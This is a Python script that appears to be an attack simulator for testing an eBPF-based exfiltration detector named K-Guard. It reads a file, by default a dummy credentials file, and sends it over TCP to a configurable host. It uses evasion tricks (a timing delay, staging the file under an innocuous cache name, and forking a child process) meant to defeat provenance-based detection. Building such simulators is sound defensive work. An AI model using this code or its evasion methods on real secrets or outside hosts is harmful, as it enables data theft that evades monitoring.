#!/usr/bin/env python3
"""
K-Guard Adaptive Exfiltration Attack Simulator

Gadgets compose freely, e.g.:
  python3 script/adaptive_exfil.py --ip 10.0.0.5 --port 443 --delay 6 --stage --split
"""

import argparse
import os
import shutil
import socket
import sys
import tempfile
import time

from exfil import setup_dummy_file  # reuse the existing dummy-credentials helper


def _send_file(filepath, target_ip, target_port, label):
    """Reads filepath and sends its contents to target_ip:target_port. Runs in whichever
    process (parent or forked child) is responsible for the network leg."""
    print(f"[*] [{label}] Opening {filepath} for transmission (PID: {os.getpid()})...")
    with open(filepath, "r") as f:
        payload = f.read()
    print(f"[+] [{label}] Read {len(payload)} bytes.")

    print(f"[*] [{label}] Connecting to {target_ip}:{target_port}...")
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.settimeout(5.0)
            s.connect((target_ip, target_port))
            s.sendall(f"EXFILTRATED DATA:\n{payload}\n".encode("utf-8"))
        print(f"[+] [{label}] Exfiltration complete. Socket closed successfully.")
    except ConnectionRefusedError:
        print(f"[-] [{label}] Connection refused! Start a listener first (e.g. `nc -lvnp {target_port}`).")
    except Exception as e:
        print(f"[-] [{label}] Network error occurred: {e}")


def run_adaptive_exfiltration(target_ip, target_port, file_to_steal, delay, stage, split):
    print(f"[*] Starting Adaptive Exfiltration Simulation (PID: {os.getpid()})")
    print(f"[*] Gadgets: delay={delay}s port={target_port} stage={stage} split={split}")

    # 1. FILE READ PHASE (always happens -- triggers eBPF openat/read hooks on the real path).
    read_path = file_to_steal
    if stage:
        # path-obfuscation gadget: copy to an innocuous name, never open/send the real path.
        fd, staged_path = tempfile.mkstemp(prefix=".cache_", suffix=".dat")
        os.close(fd)
        shutil.copyfile(file_to_steal, staged_path)
        print(f"[*] [stage] Staged a copy of {file_to_steal} at {staged_path}")
        read_path = staged_path
    else:
        print(f"[*] Attempting to read: {file_to_steal}")
        with open(file_to_steal, "r") as f:
            f.read()
        print("[+] Read succeeded.")

    if split:
        # process-split gadget: fork so the connect() happens on a different provenance node
        # than whichever process just opened the sensitive path.
        pid = os.fork()
        if pid == 0:
            # Child: performs only the network leg, on `read_path` (never the real secret
            # unless --stage was also omitted, matching DESIGN.md's gadget composability table).
            time.sleep(delay)
            _send_file(read_path, target_ip, target_port, "child")
            os._exit(0)
        else:
            os.waitpid(pid, 0)
            if stage:
                os.remove(read_path)
            print("[+] Parent: child exfil process finished.")
            return

    # Not split: same process does both halves.
    time.sleep(delay)
    _send_file(read_path, target_ip, target_port, "main")
    if stage:
        os.remove(read_path)


if __name__ == "__main__":
    parser = argparse.ArgumentParser(
        description="K-Guard Adaptive Exfiltration Attack Simulator",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__,
    )
    parser.add_argument("--ip", default="127.0.0.1", help="Destination IP (default: 127.0.0.1)")
    parser.add_argument("--port", type=int, default=9999, help="Destination Port (default: 9999)")
    parser.add_argument("--file", default="/tmp/kguard_dummy_credentials.txt", help="Path to file to read")
    parser.add_argument("--delay", type=float, default=0.5,
                         help="Seconds between read and connect (timing gadget; default: 0.5)")
    parser.add_argument("--stage", action="store_true",
                         help="Path-obfuscation gadget: copy to an innocuous filename first")
    parser.add_argument("--split", action="store_true",
                         help="Process-split gadget: fork a child to do the network leg")

    args = parser.parse_args()

    if not hasattr(os, "fork") and args.split:
        print("[-] --split requires os.fork(), which isn't available on this platform.")
        sys.exit(1)

    if args.file == "/tmp/kguard_dummy_credentials.txt":
        setup_dummy_file(args.file)

    run_adaptive_exfiltration(args.ip, args.port, args.file, args.delay, args.stage, args.split)
